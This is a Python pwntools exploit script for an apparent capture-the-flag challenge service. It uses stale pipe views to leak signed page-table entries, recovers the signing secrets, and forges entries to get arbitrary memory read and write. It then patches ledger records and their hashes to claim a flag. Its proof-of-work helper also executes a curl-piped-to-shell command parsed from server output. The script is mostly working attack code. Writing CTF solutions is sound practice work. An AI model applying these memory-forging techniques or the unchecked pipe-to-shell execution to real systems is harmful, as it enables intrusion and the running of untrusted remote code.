#!/usr/bin/env python3
from pwn import *
import subprocess
import sys
import re

context.log_level = "info"

MASK = (1 << 64) - 1

M1 = 0xBF58476D1CE4E5B9
M2 = 0x94D049BB133111EB

C1 = 0x2B992DDFA23249D6
C2 = 0x04D0F1A2C77B90582
C3 = 0xA6D9B3C81D0F77A9

def rol(x, r):
    r &= 63
    return ((x << r) & MASK) | (x >> (64 - r))

def ror(x, r):
    r &= 63
    return (x >> r) | ((x << (64 - r)) & MASK)

def mix(v):
    v &= MASK
    v = ((v ^ (v >> 30)) * M1) & MASK
    v = ((v ^ (v >> 27)) * M2) & MASK
    return (v ^ (v >> 31)) & MASK

def p64v(x):
    return p64(x & MASK)

def u64v(b, off):
    return u64(b[off:off + 8])

def u32v(b, off):
    return u32(b[off:off + 4])

def sign_pte(a1, a2, level, idx, pfn, flags):
    base = ((pfn & 0xffffffff) << 12) | flags

    v = (idx << 5) ^ flags ^ (pfn << 17) ^ (4 * level) ^ C1
    auth = (mix(v) << 4) & 0xff0
    raw = (base | auth) & MASK

    m = mix((idx << 32) ^ (level << 12) ^ C2)
    rot = ((((-level) & 0xd) + 7 * idx) & 0x1f) + 9

    x = raw ^ rol((a1 + m) & MASK, rot)
    y = ((a2 + raw + mix(level ^ (idx << 32) ^ x ^ C3)) & MASK) ^ rol(a1, 23)

    return x & MASK, y & MASK

def recover_secret_from_pte(level, idx, pfn, flags, x, y):
    base = ((pfn & 0xffffffff) << 12) | flags
    raw = (base | ((mix((idx << 5) ^ flags ^ (pfn << 17) ^ (4 * level) ^ C1) << 4) & 0xff0)) & MASK

    m = mix((idx << 32) ^ (level << 12) ^ C2)
    rot = ((((-level) & 0xd) + 7 * idx) & 0x1f) + 9

    a1 = (ror(x ^ raw, rot) - m) & MASK
    a2 = ((y ^ rol(a1, 23)) - raw - mix(level ^ (idx << 32) ^ x ^ C3)) & MASK

    return a1, a2

def h_A(b):
    v = (
        u32v(b, 36)
        ^ rol(u64v(b, 24), 19)
        ^ rol(u64v(b, 8), 7)
        ^ (u32v(b, 32) << 32)
        ^ u64v(b, 16)
        ^ u64v(b, 0)
        ^ 0x43514B3D9F2A1187
    ) & MASK
    return mix(v)

def h_C(b):
    v = (
        u32v(b, 52)
        ^ rol(u64v(b, 40), 31)
        ^ rol(u64v(b, 24), 23)
        ^ rol(u64v(b, 16), 13)
        ^ rol(u64v(b, 8), 3)
        ^ (u32v(b, 48) << 32)
        ^ u64v(b, 32)
        ^ u64v(b, 0)
        ^ 0x9B2C76A1570C4D35
    ) & MASK
    return mix(v)

def h_E(b):
    v = (
        rol(u64v(b, 8), 9)
        ^ ror(u64v(b, 32), 31)
        ^ u64v(b, 16)
        ^ u64v(b, 0)
        ^ rol(u64v(b, 24), 21)
        ^ 0x6E34F88BD14A2039
    ) & MASK
    return mix(v)

def solve_pow(io):
    data = io.recvuntil(b"solution:", timeout=3)
    if b"proof of work:" not in data:
        return

    m = re.search(rb"(curl -sSfL .+? \| sh -s .+)", data)
    if not m:
        raise RuntimeError(f"cannot parse pow:\n{data!r}")

    cmd = m.group(1).decode()
    log.info(f"PoW: {cmd}")

    sol = subprocess.check_output(["bash", "-lc", cmd]).strip()
    log.success(f"PoW solution: {sol.decode(errors='ignore')}")

    io.sendline(sol)

def start():
    if len(sys.argv) >= 4 and sys.argv[1].upper() == "REMOTE":
        io = remote(sys.argv[2], int(sys.argv[3]))
        solve_pow(io)
        return io

    if len(sys.argv) >= 3:
        io = remote(sys.argv[1], int(sys.argv[2]))
        solve_pow(io)
        return io

    return process("./service")

io = start()

def menu(x):
    io.sendlineafter(b"> ", str(x).encode())

def open_pipe(pipe_id, slots):
    menu(1)
    io.sendlineafter(b"id: ", str(pipe_id).encode())
    io.sendlineafter(b"slots: ", str(slots).encode())

def mirror_pipe(pipe_id):
    menu(2)
    io.sendlineafter(b"id: ", str(pipe_id).encode())

    line = io.recvline_contains(b"view=")
    log.info(line.decode(errors="ignore").strip())

    m = re.search(rb"view=(\d+)", line)
    if not m:
        raise RuntimeError(f"mirror parse failed: {line!r}")
    return int(m.group(1))

def drop_pipe(pipe_id):
    menu(3)
    io.sendlineafter(b"id: ", str(pipe_id).encode())

def send_packet(view, slot, x, y):
    menu(4)
    io.sendlineafter(b"view: ", str(view).encode())
    io.sendlineafter(b"slot: ", str(slot).encode())
    io.sendlineafter(b"x: ", str(x).encode())
    io.sendlineafter(b"y: ", str(y).encode())
    io.recvline_contains(b"ok")

def trace_packet(view, slot):
    menu(5)
    io.sendlineafter(b"view: ", str(view).encode())
    io.sendlineafter(b"slot: ", str(slot).encode())

    line = io.recvline_contains(b"x=0x")
    m = re.search(rb"x=0x([0-9a-fA-F]+) y=0x([0-9a-fA-F]+)", line)
    if not m:
        raise RuntimeError(f"trace parse failed: {line!r}")

    return int(m.group(1), 16), int(m.group(2), 16)

def open_workspace():
    menu(6)

    line = io.recvline_contains(b"ws=")
    log.info(line.decode(errors="ignore").strip())

    m = re.search(rb"ws=(\d+)", line)
    if not m:
        raise RuntimeError(f"workspace parse failed: {line!r}")
    return int(m.group(1))

def attach_shelf(ws, shelf):
    menu(7)
    io.sendlineafter(b"ws: ", str(ws).encode())
    io.sendlineafter(b"shelf: ", str(shelf).encode())
    io.recvline_contains(b"ok")

def fetch_slice(ws, addr, n):
    menu(8)
    io.sendlineafter(b"ws: ", str(ws).encode())
    io.sendlineafter(b"addr: ", str(addr).encode())
    io.sendlineafter(b"len: ", str(n).encode())

    line = io.recvline().strip()
    if line == b"fault":
        raise RuntimeError(f"fetch fault at {addr:#x}")
    return bytes.fromhex(line.decode())

def store_slice(ws, addr, data):
    menu(9)
    io.sendlineafter(b"ws: ", str(ws).encode())
    io.sendlineafter(b"addr: ", str(addr).encode())
    io.sendlineafter(b"len: ", str(len(data)).encode())
    io.sendlineafter(b"hex: ", data.hex().encode())
    io.recvline_contains(b"ok")

def claim_record():
    menu(13)

# -----------------------
# Build stale views
# -----------------------

# view0 -> workspace root page
open_pipe(1, 256)
view0 = mirror_pipe(1)
drop_pipe(1)

ws = open_workspace()

# view1 -> attached shelf L2/data page
open_pipe(2, 256)
view1 = mirror_pipe(2)
drop_pipe(2)

attach_shelf(ws, 0)

log.info(f"view0={view0}, view1={view1}, ws={ws}")

# Root slot 0 maps shelf 0.
root_x, root_y = trace_packet(view0, 0)

# These two leaf entries are created by attach_shelf:
#   leaf 0x1d -> pfn 1, flags 3
#   leaf 0xad -> pfn 2, flags 7
leaf_ro = trace_packet(view1, 0x1d)
leaf_rw = trace_packet(view1, 0xad)

# In this allocation order, root PTE points to pfn 24.
# Verify by checking the two known leaf PTEs.
a1 = a2 = None
for root_pfn in range(0x400):
    cand_a1, cand_a2 = recover_secret_from_pte(
        level=0,
        idx=0,
        pfn=root_pfn,
        flags=9,
        x=root_x,
        y=root_y,
    )

    if (
        sign_pte(cand_a1, cand_a2, 1, 0x1d, 1, 3) == leaf_ro
        and sign_pte(cand_a1, cand_a2, 1, 0xad, 2, 7) == leaf_rw
    ):
        a1, a2 = cand_a1, cand_a2
        log.success(f"root_pfn={root_pfn}")
        log.success(f"a1={a1:#x}")
        log.success(f"a2={a2:#x}")
        break

if a1 is None:
    raise RuntimeError("failed to recover workspace PTE secrets")

def map_pfn_rw(pfn):
    x, y = sign_pte(a1, a2, level=1, idx=0, pfn=pfn, flags=7)
    send_packet(view1, 0, x, y)

def arb_read(addr, n):
    pfn = addr >> 12
    off = addr & 0xfff
    map_pfn_rw(pfn)
    return fetch_slice(ws, off, n)

def arb_write(addr, data):
    pfn = addr >> 12
    off = addr & 0xfff
    map_pfn_rw(pfn)
    store_slice(ws, off, data)

# -----------------------
# Patch ledger
# -----------------------
#
# qword_60C0 tree starts at simulated physical address 0x8120.
# claim_record() almost passes, but three bits/checks fail:
#   C[4] must contain 0x40002004081
#   E[2] must contain 0x8000000000002491
#   A[3] final hash must be recomputed
#
# Also recompute local record hashes for C, E, A.

A_ADDR = 0x8120

A = bytearray(arb_read(A_ADDR, 48))
B = bytearray(arb_read(u64v(A, 8), 48))
C = bytearray(arb_read(u64v(B, 16), 64))
D = bytearray(arb_read(u64v(B, 24), 40))
E = bytearray(arb_read(u64v(C, 24), 48))

# Patch C[4], recompute C hash.
C[32:40] = p64v(u64v(C, 32) | 0x40002004081)
C[56:64] = p64v(h_C(C))
arb_write(u64v(B, 16), C)

# Patch E[2], recompute E hash.
E[16:24] = p64v(u64v(E, 16) | 0x8000000000002491)
E[40:48] = p64v(h_E(E))
arb_write(u64v(C, 24), E)

# Reread after patch and recompute A final/hash.
A = bytearray(arb_read(A_ADDR, 48))
B = bytearray(arb_read(u64v(A, 8), 48))
C = bytearray(arb_read(u64v(B, 16), 64))
D = bytearray(arb_read(u64v(B, 24), 40))
E = bytearray(arb_read(u64v(C, 24), 48))

final = mix(
    (
        (u32v(D, 24) << 7)
        ^ u64v(E, 16)
        ^ u64v(A, 16)
        ^ u32v(C, 48)
        ^ rol(u64v(E, 32), 15)
        ^ (u32v(B, 32) << 32)
        ^ 0x43B8D13D98A22104
    )
    & MASK
)

A[24:32] = p64v(final)
A[40:48] = p64v(h_A(A))
arb_write(A_ADDR, A)

# -----------------------
# Get flag
# -----------------------

claim_record()

data = io.recvuntil(b"}", timeout=5)
m = re.search(rb"v1t\{[^}]+\}", data)
if m:
    success(m.group(0).decode())
else:
    print(data.decode(errors="ignore"))
    io.interactive()